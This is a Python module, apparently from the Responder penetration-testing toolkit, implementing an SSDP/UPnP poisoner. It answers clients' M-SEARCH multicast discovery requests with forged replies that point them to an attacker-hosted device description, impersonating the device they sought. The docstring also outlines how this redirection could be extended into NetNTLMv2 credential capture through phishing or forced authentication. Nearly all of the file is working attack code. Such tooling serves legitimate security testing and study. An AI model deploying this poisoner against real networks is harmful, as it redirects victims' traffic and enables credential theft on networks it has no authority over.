#!/usr/bin/env python
# This file is part of Responder, a network take-over set of tools
# created and maintained by Laurent Gaffie.
# email: laurent.gaffie@gmail.com
# This program is free software: you can redistribute it and/or modify
# it under the terms of the GNU General Public License as published by
# the Free Software Foundation, either version 3 of the License, or
# (at your option) any later version.
#
# This program is distributed in the hope that it will be useful,
# but WITHOUT ANY WARRANTY; without even the implied warranty of
# MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
# GNU General Public License for more details.
#
# You should have received a copy of the GNU General Public License
# along with this program.  If not, see <http://www.gnu.org/licenses/>.
"""
SSDP / UPnP Poisoner - HTTP-over-UDP on 1900 (UPnP 1.0 / SSDP)

UPnP clients (and Windows network discovery) locate devices by multicasting an
SSDP M-SEARCH to 239.255.255.250:1900 (IPv4) / [ff02::c]:1900 (IPv6). This
poisoner answers M-SEARCH with a 200 OK whose LOCATION points at the attacker's
UPnP device description (http://<attacker>:2869/<uuid>.xml), impersonating a
device the client was looking for.

This is primarily a redirection / recon primitive, NOT a reliable hash or relay
source. The LOCATION is fetched anonymously by the client's UPnP service (not the
logged-in user), so the HTTP server on TCP 2869 does not reliably capture
NetNTLM hashes, and there is no inbound authentication to relay. Real credential
capture (the "evil-ssdp" chain) needs a device description whose presentationURL
hosts a phishing page or a forced-auth resource (a UNC path to the attacker, or a
401, that yields NetNTLMv2) that a *user* then opens -- which requires user
interaction and is not built here yet. For automatic NetNTLMv2 capture / relay,
use the LLMNR/NBT-NS/mDNS poisoners.

NOTIFY ssdp:alive / ssdp:byebye announcements are logged for recon in Analyze
mode but never answered.

Disabled by default. Enable with --ssdp (or SSDP = On in Responder.conf).
"""
import re
import sys
import uuid
from utils import *

if (sys.version_info > (3, 0)):
	from socketserver import BaseRequestHandler
else:
	from SocketServer import BaseRequestHandler

# Standard Windows "UPnP Device Host" HTTP port - where our device description
# (and the NTLM challenge) is served. Responder starts its HTTP server here when
# SSDP is enabled.
SSDP_METADATA_PORT = 2869

# Stable identity for the fake UPnP device for the life of this run.
SSDP_DEVICE_UUID = str(uuid.uuid4())


def _header(name, data):
	# Pull the value of an HTTP-over-UDP header (case-insensitive).
	m = re.search(r'^%s[ \t]*:[ \t]*(.*?)\r?$' % re.escape(name), data, re.IGNORECASE | re.MULTILINE)
	return m.group(1).strip() if m else ''


def _build_response(st, location):
	usn = 'uuid:%s::%s' % (SSDP_DEVICE_UUID, st)
	return (
		'HTTP/1.1 200 OK\r\n'
		'CACHE-CONTROL: max-age=1800\r\n'
		'EXT:\r\n'
		'LOCATION: %s\r\n'
		'SERVER: Microsoft-Windows/10.0 UPnP/1.0 Responder/1.0\r\n'
		'ST: %s\r\n'
		'USN: %s\r\n'
		'OPT: "http://schemas.upnp.org/upnp/1/0/"; ns=01\r\n'
		'\r\n'
	) % (location, st, usn)


class SSDP(BaseRequestHandler):  # SSDP / UPnP Server class
	def handle(self):
		try:
			data, soc = self.request
			data = data.decode('latin-1')
			client_ip = self.client_address[0].replace("::ffff:", "")
			first = data.split('\n', 1)[0].strip()

			if first.upper().startswith('M-SEARCH'):
				self.poison(soc, client_ip, _header('ST', data) or 'ssdp:all')
			elif first.upper().startswith('NOTIFY'):
				# Device announcement / departure - recon only, never answered.
				if settings.Config.AnalyzeMode and not settings.Config.Quiet_Mode:
					nts = _header('NTS', data)
					print(text('[Analyze mode: SSDP] NOTIFY (%s) from %-15s' % (
						nts or 'announce', color(client_ip, 3))))
		except:
			pass

	def poison(self, soc, client_ip, st):
		# Honour RespondTo / DontRespondTo allowlists.
		if RespondToThisIP(client_ip) is not True:
			return

		# A device matching the "all" search answers as the root device.
		reply_st = 'upnp:rootdevice' if st.lower() in ('ssdp:all', '') else st

		if settings.Config.AnalyzeMode:
			if not settings.Config.Quiet_Mode:
				print(text('[Analyze mode: SSDP] M-SEARCH by %-15s for %s, ignoring' % (
					color(client_ip, 3), color(st, 3))))
			SavePoisonersToDb({
				'Poisoner': 'SSDP',
				'SentToIp': self.client_address[0],
				'ForName': st,
				'AnalyzeMode': '1',
			})
			return

		# Per (client, search-target) MaxResponses budget.
		if not RecordPoisonedResponse(client_ip, st):
			return

		location = 'http://%s:%d/%s.xml' % (RespondWithIP(), SSDP_METADATA_PORT, SSDP_DEVICE_UUID)
		Buffer = _build_response(reply_st, location)
		soc.sendto(NetworkSendBufferPython2or3(Buffer), self.client_address)

		if not settings.Config.Quiet_Mode:
			print(color('[*] [SSDP] Poisoned answer sent to %-15s for %s' % (
				client_ip, st), 2, 1))
		SavePoisonersToDb({
			'Poisoner': 'SSDP',
			'SentToIp': self.client_address[0],
			'ForName': st,
			'AnalyzeMode': '0',
		})
